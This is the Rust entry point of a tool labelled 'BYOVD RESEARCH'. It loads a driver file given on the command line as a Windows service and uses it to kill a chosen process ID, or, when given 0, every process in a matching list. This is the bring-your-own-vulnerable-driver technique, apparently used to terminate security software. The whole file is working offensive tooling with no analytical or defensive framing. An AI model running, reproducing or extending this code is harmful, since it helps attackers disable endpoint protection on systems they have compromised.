mod monprocessex;
mod error;
mod minifilter;
mod usafe;
mod ioctl;

mod utils;

mod filelock;

mod filterport;

mod kvcore;
mod client;
mod process;
mod rcflctrl;
mod ioctl_client;

use std::env;
use crate::client::create_driver_client;
use crate::process::{find_matching_processes};

fn main() {
    let _ = crossterm::execute!(
        std::io::stdout(),
        crossterm::style::SetForegroundColor(crossterm::style::Color::Magenta)
    );

    println!(
        r#"
 ____  _  _   __   _  _  ____              ____  ____  ____  ____   __   ____   ___  _  _
(  _ \( \/ ) /  \ / )( \(    \            (  _ \(  __)/ ___)(  __) / _\ (  _ \ / __)/ )( \
 ) _ ( )  / (  O )\ \/ / ) D  ）           )   / ) _) \___ \ ) _) /    \ )   /( (__ ) __ (
(____/(__/   \__/  \__/ (____/            (__\_)(____)(____/(____)\_/\_/(__\_) \___)\_)(_/
 ____  _  _        ____  __    ____  _  _  ____  __ _  ____  ____   __   ____  ____  _  _
(  _ \( \/ )      (  __)(  )  (  __)( \/ )(  __)(  ( \(_  _)(___ \ /  \ (___ \( __ \/ )( \
 ) _ ( )  /        ) _) / (_/\ ) _) / \/ \ ) _) /    /  )(   / __/(  0 ) / __/ (__ () __ (
(____/(__/        (____)\____/(____)\_)(_/(____)\_)__) (__) (____) \__/ (____)(____/\_)(_/

    "#
    );

    // param 1 : BYOVD Driver sys
    let args: Vec<String> = env::args().skip(1).collect();
    if args.len() != 2 {
        println!("[!] Usage: BYOVD_RESEARCH.exe <driver-name> <PID>");
        return;
    }

    let raw_driver_name = &args[0];
    let driver_file_name = if raw_driver_name.ends_with(".sys") {
        raw_driver_name.clone()
    } else {
        format!("{}.sys", raw_driver_name)
    };

    let service_name = driver_file_name.trim_end_matches(".sys");

    // Install Minifilter Driver
    let driver_path = match env::current_exe() {
        Ok(mut path) => {
            path.pop();
            path.push(&driver_file_name);
            path
        }
        Err(e) => {
            println!("[!] Failed to get current exe path: {}", e);
            return;
        }
    };

    if !driver_path.exists() {
        println!("[!] Driver file not found at: {:?}", driver_path);
        return;
    }

    // param 2 target pid
    let target_pid: u32 = match args[1].parse() {
        Ok(pid) => pid,
        Err(_) => {
            println!("[!] Invalid PID");
            return;
        }
    };

    // let Ok(killer) = create_driver_client(&driver_file_name, service_name, &driver_path) else {
    //     println!("[!] Failed to create driver client for {}", driver_file_name);
    //     return;
    // };
    // 
    // match target_pid {
    //     0 => {
    //         if let Ok(process) = find_matching_processes() {
    //             process.into_iter().for_each(|(pid, process)| killer.execute_kill_all(pid, process));
    //         }
    //     }
    // 
    //     pid if pid > 4 => killer.execute_kill(target_pid),
    //     _ => println!("[!] Invalid PID {}", target_pid),
    // }

    match create_driver_client(&driver_file_name, service_name, &driver_path) {
        Ok(killer) => match target_pid {
            0 => find_matching_processes()
                .into_iter()
                .flatten() 
                .for_each(|(pid, name)| killer.execute_kill_all(pid, name)),
            pid if pid > 4 => killer.execute_kill(pid),
            _ => {
                println!("[!] Invalid PID {}", target_pid);
            }
        },
        Err(e) => println!("[!] Failed to initialize driver client: {}", e),
    }

}